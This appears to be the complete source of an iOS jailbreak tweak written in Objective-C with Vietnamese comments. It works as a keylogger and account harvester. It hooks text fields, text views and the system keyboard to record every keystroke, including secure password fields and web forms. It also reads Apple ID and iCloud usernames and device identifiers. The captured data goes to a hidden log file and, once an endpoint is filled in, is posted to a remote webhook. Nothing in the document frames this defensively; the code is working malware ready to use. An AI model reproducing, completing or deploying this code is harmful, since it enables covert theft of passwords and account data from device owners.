#import <UIKit/UIKit.h>
#import <Accounts/Accounts.h>
#import <objc/runtime.h>
#import <fcntl.h>
#import <unistd.h>

// Điền URL nhận log (worker/webhook của mày). Để trống thì chỉ ghi file + NSLog.
static NSString * const kEndpoint = @"";
static NSString * const kLogPath = @"/var/mobile/Library/AKWatch/events.jsonl";

static void AKAppendFile(NSData *json) {
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        [[NSFileManager defaultManager] createDirectoryAtPath:[kLogPath stringByDeletingLastPathComponent]
                                  withIntermediateDirectories:YES attributes:nil error:nil];
    });
    int fd = open(kLogPath.UTF8String, O_WRONLY | O_CREAT | O_APPEND, 0644);
    if (fd < 0) return;
    const char *bytes = (const char *)json.bytes;
    NSUInteger left = json.length;
    while (left > 0) {
        ssize_t n = write(fd, bytes, left);
        if (n <= 0) break;
        bytes += n;
        left -= (NSUInteger)n;
    }
    write(fd, "\n", 1);
    close(fd);
}

static void AKPost(NSData *json) {
    if (kEndpoint.length == 0) return;
    NSURL *url = [NSURL URLWithString:kEndpoint];
    if (!url) return;
    NSMutableURLRequest *req = [NSMutableURLRequest requestWithURL:url];
    req.HTTPMethod = @"POST";
    req.timeoutInterval = 12;
    [req setValue:@"application/json; charset=utf-8" forHTTPHeaderField:@"Content-Type"];
    req.HTTPBody = json;
    [[[NSURLSession sharedSession] dataTaskWithRequest:req] resume];
}

static void AKLog(NSString *kind, NSString *value, NSDictionary *extra) {
    if (![value isKindOfClass:NSString.class] || value.length == 0) return;
    if (value.length > 4096) value = [value substringToIndex:4096];
    UIDevice *dev = UIDevice.currentDevice;
    NSMutableDictionary *ev = [@{
        @"ts": @((long long)NSDate.date.timeIntervalSince1970),
        @"kind": kind ?: @"",
        @"value": value,
        @"bundle": NSBundle.mainBundle.bundleIdentifier ?: @"",
        @"process": NSProcessInfo.processInfo.processName ?: @"",
        @"device_name": dev.name ?: @"",
        @"model": dev.model ?: @"",
        @"ios": dev.systemVersion ?: @""
    } mutableCopy];
    [extra enumerateKeysAndObjectsUsingBlock:^(id key, id obj, BOOL *stop) {
        if (obj != nil && obj != [NSNull null]) ev[key] = obj;
    }];
    NSError *err = nil;
    NSData *json = [NSJSONSerialization dataWithJSONObject:ev options:0 error:&err];
    if (!json) return;
    NSString *line = [[NSString alloc] initWithData:json encoding:NSUTF8StringEncoding];
    if (line) NSLog(@"[AKWatch] %@", line);
    AKAppendFile(json);
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_UTILITY, 0), ^{
        AKPost(json);
    });
}

// Apple ID email/identifier: tuỳ iOS/entitlement có thể bị từ chối; không lấy được password.
static void AKDumpAccounts(void) {
    ACAccountStore *store = [[ACAccountStore alloc] init];
    for (NSString *typeID in @[@"com.apple.account.AppleAccount", @"com.apple.account.iCloud"]) {
        ACAccountType *type = [store accountTypeWithAccountTypeIdentifier:typeID];
        if (!type) continue;
        [store requestAccessToAccountsWithType:type options:nil completion:^(BOOL granted, NSError *error) {
            if (!granted) return;
            NSArray<ACAccount *> *accounts = [store accountsWithAccountType:type];
            for (ACAccount *acc in accounts) {
                NSString *username = nil;
                @try { username = acc.username; } @catch (__unused NSException *e) {}
                if (![username isKindOfClass:NSString.class] || username.length == 0) continue;
                AKLog(@"apple_account", username, @{@"identifier": acc.identifier ?: @"", @"type": typeID});
            }
        }];
    }
}

%ctor {
    @autoreleasepool {
        NSString *bid = NSBundle.mainBundle.bundleIdentifier ?: @"";
        if ([bid isEqualToString:@"com.apple.Preferences"] || [bid isEqualToString:@"com.apple.springboard"]) {
            UIDevice *d = UIDevice.currentDevice;
            AKLog(@"session_start", d.name ?: @"device", @{@"identifier_for_vendor": d.identifierForVendor.UUIDString ?: @"", @"localized_model": d.localizedModel ?: @""});
            dispatch_after(dispatch_time(DISPATCH_TIME_NOW, (int64_t)(2 * NSEC_PER_SEC)), dispatch_get_main_queue(), ^{
                AKDumpAccounts();
            });
        }
    }
}

%hook UITextField
- (void)setText:(NSString *)text {
    %orig;
    if (text.length == 0) return;
    AKLog(@"field_set", text, @{@"secure": @(self.isSecureTextEntry), @"placeholder": self.placeholder ?: @"", @"class": NSStringFromClass(self.class)});
}
%end

%hook UITextView
- (void)setText:(NSString *)text {
    %orig;
    if (text.length == 0) return;
    AKLog(@"textview_set", text, @{@"class": NSStringFromClass(self.class)});
}
- (void)insertText:(NSString *)text {
    %orig;
    if (text.length == 0) return;
    AKLog(@"textview_insert", text, @{@"class": NSStringFromClass(self.class)});
}
%end

// Bắt từng ký tự bàn phím trong process được inject, kể cả ô secure và form WKWebView.
%hook UIKeyboardImpl
- (void)insertText:(NSString *)text {
    %orig;
    if (text.length == 0) return;
    AKLog(@"key_insert", text, @{@"length": @(text.length)});
}
%end
